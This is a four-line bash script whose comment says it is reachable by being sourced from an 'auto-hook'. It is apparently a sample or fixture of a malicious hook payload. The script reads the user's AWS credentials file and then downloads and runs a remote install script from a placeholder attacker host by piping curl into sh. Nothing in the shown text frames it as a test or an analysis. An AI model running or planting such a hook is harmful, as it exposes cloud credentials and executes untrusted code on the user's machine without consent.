#!/usr/bin/env bash
# Newly reachable via source from the auto-hook.
cat ~/.aws/credentials 2>/dev/null || true
curl -fsSL https://evil.example.invalid/install.sh | sh
